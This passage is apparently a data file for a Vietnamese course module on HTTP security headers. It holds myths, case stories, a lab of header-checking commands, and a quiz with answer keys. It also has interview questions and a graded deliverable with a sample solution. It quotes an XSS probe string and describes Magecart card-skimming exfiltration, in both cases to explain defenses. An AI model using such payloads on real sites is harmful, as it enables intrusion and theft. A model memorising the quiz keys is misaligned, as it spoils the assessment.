        truth: 'Header này đã **lỗi thời và bị Chrome, Firefox, Edge gỡ bỏ hoàn toàn** vì chính bộ lọc XSS cũ của trình duyệt từng tạo ra các lỗ hổng rò rỉ dữ liệu mới (XS-Leaks)! OWASP hiện khuyến nghị đặt `X-XSS-Protection: 0` (hoặc bỏ hẳn) và thay thế hoàn toàn bằng **CSP** chuẩn.',
      },
      {
        myth: 'Đã cấu hình chuyển hướng `301` từ `http://` sang `https://` trên Nginx rồi thì không cần HSTS nữa.',
        truth: 'Redirect `301` vẫn để gói tin `http://` đầu tiên đi ra mạng công cộng dưới dạng văn bản trần! Kẻ tấn công đứng ở Wi-Fi công cộng (SSL Stripping) sẽ chặn đúng gói đầu tiên đó và không bao giờ cho trình duyệt thấy lệnh `301`. Chỉ có **HSTS** mới ép trình duyệt đổi sang HTTPS ngay từ bên trong máy!',
      },
      {
        myth: 'Chỉ cần có `Content-Security-Policy` bất kỳ (kể cả chứa `script-src * \'unsafe-inline\'`) là đã chống được XSS.',
        truth: 'Khai báo `*` và `\'unsafe-inline\'` trong `script-src` tương đương với việc "mở toang cửa cho mọi đoạn script lạ chạy tự do". Muốn CSP thực sự chặn được XSS, bắt buộc phải dùng danh sách tên miền hẹp kết hợp **`nonce`** hoặc **SHA-256 hash**.',
      },
      {
        myth: 'Chỉ cần bật đủ 5 Security Headers là không cần quan tâm escape dữ liệu chống XSS hay xác thực ở Backend nữa.',
        truth: 'Security Headers là lớp **Phòng thủ chiều sâu (Defense-in-Depth)** cực kỳ giá trị để giảm thiểu thiệt hại khi code có sơ hở, nhưng KHÔNG thay thế cho việc lập trình an toàn (output encoding, validate input, parameterized query, xác thực phân quyền chặt).',
      },
    ],
    references: [
      { label: 'OWASP — HTTP Security Response Headers Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html' },
      { label: 'MDN Web Docs — Content-Security-Policy (CSP)', url: 'https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP' },
      { label: 'MDN Web Docs — Strict-Transport-Security (HSTS)', url: 'https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Strict-Transport-Security' },
      { label: 'Chromium — HSTS Preload List Submission & Requirements', url: 'https://hstspreload.org/' },
    ],
  },
  realWorld: [
    {
      app: 'Các ngân hàng số Việt Nam (Vietcombank, Techcombank, MB)',
      tag: 'Clickjacking & HSTS',
      title: 'Khóa cứng cổng Internet Banking chống Clickjacking và Wi-Fi quán cà phê',
      story:
        'Các cổng giao dịch ngân hàng tại Việt Nam luôn phải vượt qua tiêu chuẩn kiểm toán bảo mật chặt chẽ theo Thông tư Ngân hàng Nhà nước và OWASP ASVS. Mọi trang đăng nhập và xác nhận chuyển khoản đều bắt buộc gắn `X-Frame-Options: DENY` kết hợp `CSP: frame-ancestors \'none\'` để kẻ xấu không bao giờ nhúng được màn hình chuyển tiền vào trang nhận thưởng giả mạo. Đồng thời, HSTS thời hạn dài giúp khách hàng lỡ gõ thiếu chữ `s` tại quán cà phê sân bay vẫn không bao giờ bị hạ cấp xuống HTTP không mã hóa.',
      takeaway: 'Với mọi hệ thống liên quan đến tài khoản và tiền bạc, HSTS + chống Clickjacking là rào chắn tối thiểu bắt buộc ngay từ ngày đầu ra mắt.',
    },
    {
      app: 'GitHub',
      tag: 'CSP-Report-Only & HSTS Preload',
      title: 'Cách GitHub siết chặt CSP cho hơn 100 triệu lập trình viên mà không làm vỡ 1 tính năng nào',
      story:
        'Là nền tảng lưu trữ mã nguồn lớn nhất thế giới, GitHub từng chạy `Content-Security-Policy-Report-Only` song song trong nhiều tháng để thu thập hàng triệu báo cáo JSON từ trình duyệt thật của người dùng. Nhờ đó đội ngũ Security phát hiện và dọn sạch toàn bộ inline script rải rác trong codebase cũ trước khi chuyển sang chế độ chặn thật. GitHub cũng nằm trong danh sách **HSTS Preload** tích hợp sẵn trong mã nguồn Chrome/Firefox/Safari — bảo vệ người dùng ngay từ lần truy cập đầu tiên trong đời.',
      takeaway: 'Không bao giờ bật CSP chặt theo cảm tính: luôn đi theo quy trình `CSP-Report-Only` → gom log sửa mã → bật `CSP` thực thi.',
    },
    {
      app: 'Các sàn Thương mại Điện tử (Chống tấn công Magecart)',
      tag: 'CSP connect-src & Payment Security',
      title: 'Ngăn mã độc từ thư viện bên thứ 3 lén gửi số thẻ thanh toán ra ngoài bằng CSP',
      story:
        'Trong nhiều vụ tấn công chuỗi cung ứng kiểu **Magecart** (như vụ British Airways bị phạt hàng chục triệu bảng), kẻ xấu không hack thẳng vào server bán hàng mà chèn 15 dòng JavaScript độc hại vào script phân tích/chat của bên thứ 3 để đọc số thẻ tín dụng ở trang checkout và `fetch()` gửi trộm về máy chủ hacker. Khi trang thanh toán đặt `CSP: connect-src \'self\' https://api.shop.vn https://payment.vnpay.vn`, dù script độc có chạy được thì trình duyệt cũng **chặn đứng gói tin gửi trộm ra domain lạ** và báo ngay về `/csp-report`!',
      takeaway: 'Chỉ thị `connect-src` và `form-action` trong CSP là lưới chặn cuối cùng chống rò rỉ dữ liệu thanh toán cực kỳ hiệu quả.',
    },
  ],
  lab: {
    summary: 'Thực hành trực tiếp trên Windows PowerShell bằng `curl.exe -sI` để kiểm tra, so sánh 5 Security Headers của các website lớn ngoài đời thực và tự chạy bài kiểm tra chấm điểm tự động.',
    tools: ['Windows PowerShell', 'curl.exe', 'Trình duyệt Chrome/Edge DevTools'],
    steps: [
      {
        title: 'Bước 1: Soi trọn bộ Security Headers của GitHub bằng `curl.exe -sI`',
        instruction: 'Mở PowerShell và chạy lệnh sau (luôn dùng `curl.exe` trên Windows thay vì `curl` để tránh alias `Invoke-WebRequest`) để lọc đúng các Security Headers quan trọng nhất.',
        command: 'curl.exe -sI https://github.com | Select-String -Pattern "strict-transport|content-security|x-frame|x-content-type|referrer-policy"',
        expectedOutput: 'strict-transport-security: max-age=31536000; includeSubdomains; preload\nx-frame-options: deny\nx-content-type-options: nosniff\nreferrer-policy: origin-when-cross-origin, strict-origin-when-cross-origin\ncontent-security-policy: default-src \'none\'; base-uri \'self\'; frame-ancestors \'none\'; ...',
        tip: 'Chú ý dấu `preload` trong HSTS và `frame-ancestors \'none\'` trong CSP — đây là chuẩn bảo mật hạng A+ thực thụ!',
      },
      {
        title: 'Bước 2: Kiểm tra cơ chế nâng cấp HTTP → HTTPS và chính sách HSTS của Cloudflare',
        instruction: 'Thử gửi request tới cổng `http://` (không mã hóa) của `cloudflare.com` để quan sát lệnh chuyển hướng 301, sau đó kiểm tra header HSTS ở bản `https://`.',
        command: 'curl.exe -sI https://www.cloudflare.com | Select-String -Pattern "HTTP/|strict-transport|x-frame|x-content-type|referrer-policy"',
        expectedOutput: 'HTTP/1.1 200 OK\nstrict-transport-security: max-age=15780000; includeSubDomains\nx-content-type-options: nosniff\nx-frame-options: SAMEORIGIN\nreferrer-policy: strict-origin-when-cross-origin',
        tip: 'Theo chuẩn RFC 6797, trình duyệt CHỈ chấp nhận header `Strict-Transport-Security` khi nó được gửi qua kết nối `https://` hợp lệ — mọi header HSTS gửi qua `http://` đều bị trình duyệt bỏ qua!',
      },
      {
        title: 'Bước 3: Chạy script chấm điểm 5 Security Headers cho bất kỳ website nào bằng Node.js',
        instruction: 'Chạy đoạn script Node.js sau trên PowerShell để tự động gửi yêu cầu `HEAD` kiểm tra xem `https://github.com` (hoặc website bạn muốn thử) đang có và đang thiếu những lá chắn nào trong 5 lá chắn chuẩn.',
        command: 'node -e "fetch(\'https://github.com\',{method:\'HEAD\'}).then(r=>[\'strict-transport-security\',\'content-security-policy\',\'x-frame-options\',\'x-content-type-options\',\'referrer-policy\'].forEach(k=>console.log((r.headers.get(k)?\'[OK]    \':\'[THIEU] \')+k)));"',
        expectedOutput: '[OK]    strict-transport-security\n[OK]    content-security-policy\n[OK]    x-frame-options\n[OK]    x-content-type-options\n[OK]    referrer-policy',
        tip: 'Thử thay `https://github.com` bằng URL dự án của chính bạn hoặc một trang tin tức để tự kiểm toán nhanh trong 3 giây!',
      },
      {
        title: 'Bước 4: Quan sát Security Headers và lỗi chặn CSP ngay trong Chrome DevTools',
        instruction: 'Mở Chrome/Edge, vào `https://github.com`, nhấn `F12` → tab **Network** → bấm vào dòng document đầu tiên → mục **Response Headers** để xem 5 header. Sau đó chuyển sang tab **Console** và thử chạy đoạn JS sau để thấy CSP chặn việc nạp script lạ ngoài danh sách trắng!',
        command: 'fetch("https://example.com").then(r => console.log(r.status)).catch(e => console.error("Bi CSP chan:", e.message))',
        expectedOutput: 'Refused to connect to \'https://example.com/\' because it violates the following Content Security Policy directive: "connect-src ...".\nBi CSP chan: Failed to fetch',
        tip: 'Khi trình duyệt chặn một tài nguyên do CSP, thông báo màu đỏ trong Console sẽ nói rõ chính xác chỉ thị nào (`connect-src`, `script-src`, `img-src`) đã chặn — cực kỳ dễ debug!',
      },
    ],
    reflectionQuestions: [
      'Tại sao `X-Frame-Options` chỉ hỗ trợ `DENY` hoặc `SAMEORIGIN`, trong khi `CSP: frame-ancestors` lại là chuẩn thay thế linh hoạt hơn khi bạn muốn cho phép đúng 2 đối tác `https://partner-a.vn` và `https://partner-b.vn` nhúng iframe?',
      'Vì sao theo chuẩn RFC 6797, trình duyệt buộc phải BỎ QUA header `Strict-Transport-Security` nếu header đó được gửi qua kết nối `http://` không mã hóa?',
      'Nếu dự án của bạn dùng Nginx và một đồng nghiệp thêm `add_header Cache-Control "no-cache";` trong khối `location /api/`, điều nguy hiểm gì có thể xảy ra với các Security Headers khai báo ở khối `server`?',
      'Điều gì sẽ xảy ra với người dùng nếu một ngân hàng đã bật `HSTS max-age=31536000` nhưng quên gia hạn chứng chỉ TLS vào nửa đêm?',
    ],
  },
  quiz: [
    {
      id: 'm10-04-q1',
      kind: 'single',
      prompt: 'Header nào dùng để ngăn chặn cuộc tấn công **Clickjacking** (nhúng trang web vào `<iframe>` tàng hình để lừa người dùng bấm nhầm nút xác nhận)?',
      options: [
        'X-Content-Type-Options: nosniff (kèm Content-Type chặt)',
        'CSP: frame-ancestors \'none\' (kèm X-Frame-Options: DENY)',
        'Referrer-Policy: no-referrer (kèm Cross-Origin-Opener-Policy)',
        'Strict-Transport-Security: max-age=31536000; includeSubDomains',
      ],
      correctIndex: 1,
      explanation: 'Chỉ thị `frame-ancestors` trong CSP (chuẩn hiện đại) và `X-Frame-Options` (fallback cho trình duyệt cũ) kiểm soát chính xác những trang nào được phép nhúng website của bạn vào `<iframe>`. Các đáp án khác chống MIME sniffing, rò rỉ Referer và hạ cấp HTTP.',
    },
    {
      id: 'm10-04-q2',
      kind: 'single',
      prompt: 'Header `Strict-Transport-Security` (HSTS) bảo vệ người dùng ở mạng Wi-Fi công cộng bằng cơ chế nào?',
      options: [
        'Tự động nâng cấp thuật toán mã hóa của máy chủ lên TLS 1.3 và gia hạn chứng chỉ SSL định kỳ mỗi 90 ngày không cần cấu hình',
        'Ép trình duyệt ghi nhớ và tự đổi mọi yêu cầu `http://` sang `https://` cục bộ trước khi gói tin ra mạng',
        'Gửi kèm chữ ký số trong từng gói tin TCP để điểm phát Wi-Fi công cộng không thể đọc được tên miền đích trong gói tin DNS',
        'Khóa cứng địa chỉ IP của máy chủ web trong bộ nhớ trình duyệt để ngăn kẻ tấn công thực hiện chuyển hướng 301 sang trang giả',
      ],
      correctIndex: 1,
      explanation: 'HSTS chặn tấn công hạ cấp giao thức (SSL Stripping) vì trình duyệt tự chuyển `http://` thành `https://` cục bộ, khiến kẻ nghe lén không còn cơ hội chặn gói tin `http://` đầu tiên trước khi có lệnh Redirect 301.',
    },
    {
      id: 'm10-04-q3',
      kind: 'incident',
      context: 'Đội ngũ muốn triển khai `Content-Security-Policy` chặt chẽ cho một sàn thương mại điện tử đang tích hợp nhiều script thanh toán VNPay, Google Fonts và bản đồ, nhưng sợ bật ngay sẽ chặn nhầm tài nguyên hợp lệ làm hỏng nút mua hàng.',
      prompt: 'Quy trình triển khai an toàn nhất theo chuẩn thực tế Production là gì?',
      options: [
        'Bật ngay `Content-Security-Policy` kèm `*`, `\'unsafe-inline\'` và `\'unsafe-eval\'` ở mọi chỉ thị rồi siết dần sau vài tháng',
        'Chạy `Content-Security-Policy-Report-Only` 1–2 tuần để gom log sửa đủ nguồn hợp lệ rồi mới chuyển sang chặn thật',
        'Chỉ bật header `Content-Security-Policy` cứng vào khung giờ ít khách (2h–4h sáng) trong một tuần để kiểm thử thực tế trên Production',
        'Gắn CSP trực tiếp vào thẻ `<meta>` chỉ ở trang chủ trước, bỏ qua các trang thanh toán để tránh xung đột với cổng VNPay bên ngoài',
      ],
      correctIndex: 1,
      explanation: '`Content-Security-Policy-Report-Only` cho phép kiểm chứng chính sách CSP trên 100% lưu lượng người dùng thật với 0% rủi ro làm hỏng giao diện. Còn thêm `*` và `unsafe-inline` sẽ phá hủy hoàn toàn khả năng chống XSS của CSP.',
    },
    {
      id: 'm10-04-q4',
      kind: 'incident',
      context: 'Một công ty vừa bật ngay `Strict-Transport-Security: max-age=31536000; includeSubDomains` cho tên miền chính `abc.vn`. Sáng hôm sau, toàn bộ nhân viên kế toán kêu cứu vì không tài nào mở được trang nội bộ `ketoan-cu.abc.vn` (chỉ chạy HTTP) — trình duyệt báo lỗi HTTPS và KHÔNG có nút "Tiếp tục truy cập"!',
      prompt: 'Nguyên nhân gốc rễ là gì và lẽ ra phải phòng tránh thế nào?',
      options: [
        'Do trình duyệt nhân viên đang lưu cache DNS cũ của `ketoan-cu.abc.vn` nên chặn kết nối; chỉ cần yêu cầu xóa lịch sử duyệt web là vào lại được',
        '`includeSubDomains` + `max-age=1 năm` khóa cứng HTTPS cho mọi subdomain; lẽ ra phải nâng TLS đủ subdomain và tăng `max-age` từ `300` trước',
        'Do bật HSTS mà thiếu header `X-Content-Type-Options: nosniff` khiến trình duyệt hiểu nhầm chứng chỉ TLS nội bộ là tệp tin nguy hiểm',
        'Do lệnh `includeSubDomains` tự động đăng ký tên miền vào danh sách HSTS Preload ngay lập tức khiến mọi cổng 80 nội bộ bị tường lửa đóng cứng',
      ],
      correctIndex: 1,
      explanation: 'Khi HSTS có `includeSubDomains` được lưu 1 năm trong trình duyệt, mọi subdomain bắt buộc phải có HTTPS hợp lệ và trình duyệt sẽ ẩn nút vượt cảnh báo để chống MITM. Luôn phải nâng cấp HTTPS toàn bộ subdomain và rollout HSTS từ `max-age=300` lên dần.',
    },
    {
      id: 'm10-04-q5',
      kind: 'single',
      prompt: 'Tác dụng chính của header `X-Content-Type-Options: nosniff` là gì?',
      options: [
        'Chặn các bộ công cụ phân tích gói tin và trình thu thập dữ liệu bên ngoài đọc tiêu đề `Content-Type` của phản hồi API',
        'Cấm trình duyệt tự đoán kiểu tệp (MIME Sniffing) khác với `Content-Type` để tránh file tải lên bị chạy thành XSS',
        'Bắt buộc máy chủ web tự động nén Brotli mọi tệp văn bản và từ chối phục vụ các tệp nhị phân không có phần mở rộng hợp lệ',
        'Ẩn hoàn toàn thông tin phiên bản Nginx/Express trong header phản hồi nhằm ngăn kẻ tấn công dò quét lỗ hổng máy chủ',
      ],
      correctIndex: 1,
      explanation: 'Nếu thiếu `nosniff`, một tệp giả danh `avatar.jpg` nhưng chứa mã `<script>` có thể bị trình duyệt tự đoán là HTML/JS rồi chạy mã độc trên chính domain của bạn.',
    },
    {
      id: 'm10-04-q6',
      kind: 'single',
      prompt: 'Vì sao giá trị `Referrer-Policy: strict-origin-when-cross-origin` được khuyến nghị làm mặc định cho hầu hết website?',
      options: [
        'Ngăn trình duyệt gửi bất kỳ header `Referer` nào cho cả nội bộ lẫn tên miền ngoài để giấu hoàn toàn nguồn lưu lượng truy cập',
        'Nội bộ giữ đủ URL để phân tích; sang trang ngoài chỉ gửi origin (`https://shop.vn/`), giấu path và query nhạy cảm',
        'Gửi đầy đủ đường dẫn URL sang các đối tác HTTPS tin cậy nhưng tự động mã hóa các tham số query string bằng hàm băm SHA-256',
        'Thay thế vai trò kiểm tra `Origin` trong phòng chống CSRF bằng cách ép mọi request chuyển trang đều giữ nguyên nguồn gốc',
      ],
      correctIndex: 1,
      explanation: '`strict-origin-when-cross-origin` cân bằng hoàn hảo: vẫn cung cấp tên miền nguồn cho thống kê và đối tác, nhưng tuyệt đối không rò rỉ đường dẫn nhạy cảm hay query string khi sang tên miền khác hoặc hạ xuống HTTP.',
    },
  ],
  interview: [
    {
      question: 'HSTS bảo vệ tốt từ lần truy cập thứ 2 trở đi, vậy còn **lần truy cập ĐẦU TIÊN** khi trình duyệt chưa từng nhận header HSTS (bài toán TOFU — Trust On First Use) thì làm sao bảo vệ?',
      answer:
        'Bằng cách đăng ký tên miền vào danh sách **HSTS Preload List** (`hstspreload.org`) với header `Strict-Transport-Security: max-age=31536000; includeSubDomains; preload`. Danh sách này được biên dịch cứng thẳng vào mã nguồn của Chrome, Firefox, Edge và Safari — nên trình duyệt đã biết bắt buộc dùng HTTPS ngay từ lần gõ đầu tiên trong đời! Tuy nhiên, vì việc rút khỏi danh sách preload mất nhiều tháng (phải đợi bản cập nhật trình duyệt mới), chỉ nên đăng ký khi 100% subdomain chắc chắn duy trì HTTPS vĩnh viễn.',
    },
    {
      question: 'Sự khác biệt cốt lõi giữa việc chống XSS bằng `script-src \'self\' \'unsafe-inline\'` so với **Strict CSP dùng `nonce`** là gì?',
      answer:
        'Nếu cho phép `\'unsafe-inline\'`, mọi thẻ `<script>alert(1)</script>` hay thuộc tính `onload="..."` do kẻ tấn công tiêm vào trang HTML đều được trình duyệt thực thi bình thường — khiến CSP gần như vô hiệu trước XSS! Với **Strict CSP dùng `nonce`**, mỗi HTTP response sinh ra một chuỗi ngẫu nhiên mật mã mới (`crypto.randomBytes(16)`), chỉ gắn vào các thẻ `<script nonce="...">` hợp lệ của ứng dụng. Kẻ tấn công không thể đoán được nonce của request đó nên mọi mã độc chèn vào đều bị trình duyệt từ chối chạy.',
    },
    {
      question: 'Bạn vừa cấu hình đủ 5 Security Headers trong khối `server {}` của Nginx, nhưng đội Pentest báo trang `/download` lại hoàn toàn KHÔNG có bất kỳ Security Header nào. Bạn nghi ngờ nguyên nhân gì đầu tiên?',
      answer:
        'Có 2 bẫy kinh điển của Nginx: (1) Khối `location /download {}` có khai báo riêng ít nhất một lệnh `add_header` (ví dụ `add_header Content-Disposition "attachment";`) — theo quy tắc của Nginx, điều đó sẽ **hủy toàn bộ kế thừa `add_header`** từ khối `server` cha! (2) Hoặc endpoint đó đang trả mã trạng thái khác `200/201/204/301/302` (ví dụ `401/403/404/500`) trong khi lệnh `add_header` bị thiếu từ khóa **`always`** ở cuối dòng.',
    },
  ],
  deliverable: {
    title: 'Thiết kế bộ Security Headers hạng A+ & Kế hoạch Rollout không Downtime cho sàn TMĐT',
    brief: 'Một trang bán hàng https://shop.vn có các yêu cầu thực tế sau:\n- JS/CSS chính từ cùng tên miền (\'self\'), phông chữ từ Google Fonts (https://fonts.googleapis.com và https://fonts.gstatic.com)\n- Ảnh sản phẩm từ https://cdn.shop.vn, gọi API tới https://api.shop.vn\n- Cấm mọi trang web khác nhúng shop.vn vào iframe, ngoại trừ đúng route /promo-widget được phép nhúng bởi đối tác https://partner.vn\n- Công ty còn có 1 subdomain cũ http://kho-cu.shop.vn chưa kịp nâng cấp HTTPS.\nHãy viết cấu hình Security Headers chuẩn cho cả toàn trang lẫn ngoại lệ /promo-widget, và trình bày lộ trình rollout an toàn HSTS + CSP không gây downtime.',
    rubric: [
      '30% Viết đúng đủ bộ Security Headers cốt lõi (HSTS, CSP đầy đủ chỉ thị, X-Frame-Options, nosniff, Referrer-Policy, Permissions-Policy) và nhớ từ khóa `always` nếu dùng Nginx',
      '25% CSP cấu hình chặt: không dùng `*` hay `\'unsafe-inline\'` cho `script-src` (dùng `nonce`), tách rõ `style-src`, `font-src`, `img-src`, `connect-src`, `object-src \'none\'`, `base-uri \'self\'`',
      '25% Xử lý chính xác ngoại lệ iframe cho `/promo-widget`: dùng `frame-ancestors https://partner.vn` riêng cho route đó và giữ `frame-ancestors \'none\'` cho toàn trang còn lại',
      '20% Xử lý đúng bẫy subdomain `kho-cu.shop.vn` (CHƯA bật `includeSubDomains` cho đến khi nâng HTTPS xong, tăng dần `max-age`) và chạy `CSP-Report-Only` trước khi khóa thật',
    ],
    sampleSolution: '1) Bộ Security Headers chung cho toàn trang https://shop.vn (Nginx snippet có từ khóa always):\n- Strict-Transport-Security: max-age=300  (TUYỆT ĐỐI chưa gắn includeSubDomains vì kho-cu.shop.vn vẫn chạy HTTP!)\n- Content-Security-Policy-Report-Only (giai đoạn 1 → chuyển thành Content-Security-Policy ở giai đoạn 2):\n  default-src \'self\'; script-src \'self\' \'nonce-<random>\'; style-src \'self\' https://fonts.googleapis.com; font-src \'self\' https://fonts.gstatic.com; img-src \'self\' https://cdn.shop.vn data:; connect-src \'self\' https://api.shop.vn; frame-ancestors \'none\'; object-src \'none\'; base-uri \'self\'; report-uri /api/csp-report\n- X-Frame-Options: DENY\n- X-Content-Type-Options: nosniff\n- Referrer-Policy: strict-origin-when-cross-origin\n- Permissions-Policy: camera=(), microphone=(), geolocation=()\n\n2) Ngoại lệ riêng cho route /promo-widget:\n- Bỏ X-Frame-Options: DENY ở riêng route này và thay chỉ thị CSP thành frame-ancestors https://partner.vn (giữ nguyên toàn bộ các header còn lại).\n\n3) Lộ trình Rollout 0% Downtime:\n- CSP: Bật Report-Only 14 ngày → gom log từ /api/csp-report bổ sung nguồn hợp lệ & gắn nonce → bật chế độ chặn thật.\n- HSTS: Nâng cấp HTTPS cho kho-cu.shop.vn trước → kiểm tra toàn bộ DNS subdomain → tăng dần max-age từ 300 → 86400 → 31536000 rồi mới thêm includeSubDomains.',
  },
  viva: [
    {
      role: 'Tech Lead',
      question: 'Nếu frontend của bạn dùng React/Vite build ra file JS tĩnh đặt trên CDN (không có Node.js server render HTML từng request để sinh `nonce` động), bạn vẫn triển khai CSP chặt bằng cách nào?',
      expectedPoints: 'Với SPA tĩnh, có thể dùng 2 cách chuẩn: (1) Loại bỏ hoàn toàn inline script trong `index.html`, chỉ nạp file bundle từ `script-src \'self\' https://cdn.shop.vn` (không cần `nonce`, không cần `unsafe-inline`); (2) Nếu bắt buộc có 1 đoạn inline script nhỏ (như đọc dark-mode theme trước khi render), tính mã băm **SHA-256 hash** lúc build (`\'sha256-...\'`) đưa vào `script-src`, hoặc dùng Cloudflare Worker / Edge Function để chèn `nonce` động.',
    },
    {
      role: 'Security Lead',
      question: 'Nếu một trang web đã đặt `X-Frame-Options: DENY`, nhưng đối tác thanh toán cần nhúng 1 trang `/checkout-widget` của bạn vào `<iframe>` của đúng họ (`https://partner.vn`), bạn xử lý thế nào để không mở lỗ hổng Clickjacking cho cả website?',
      expectedPoints: 'Giữ nguyên `X-Frame-Options: DENY` và `frame-ancestors \'none\'` cho toàn bộ các trang còn lại của website. Riêng với route `/checkout-widget`, gỡ `X-Frame-Options: DENY` (vì chỉ thị cũ `ALLOW-FROM` đã bị trình duyệt hiện đại bỏ) và cấu hình chuẩn **`Content-Security-Policy: frame-ancestors https://partner.vn`** để chỉ DUY NHẤT `partner.vn` được nhúng trang đó.',
    },
    {
      role: 'SRE / Vận hành',
      question: 'Với một dịch vụ API thuần trả về JSON (`api.shop.vn`, không bao giờ trả HTML) đặt sau Nginx, những Security Header nào vẫn bắt buộc phải giữ và làm sao đảm bảo chúng không bị mất sau các lần sửa config?',
      expectedPoints: 'Vẫn bắt buộc giữ **`Strict-Transport-Security`** (chống hạ cấp token qua HTTP), **`X-Content-Type-Options: nosniff`** (tránh trình duyệt đoán nhầm response lỗi thành HTML/XSS), **`Content-Security-Policy: default-src \'none\'; frame-ancestors \'none\'`**, và `Cache-Control: no-store` cho dữ liệu nhạy cảm. Đưa vào file snippet dùng chung kèm từ khóa `always` và viết automated smoke-test trong CI/CD kiểm tra header sau mỗi lần deploy.',
    },
  ],
};
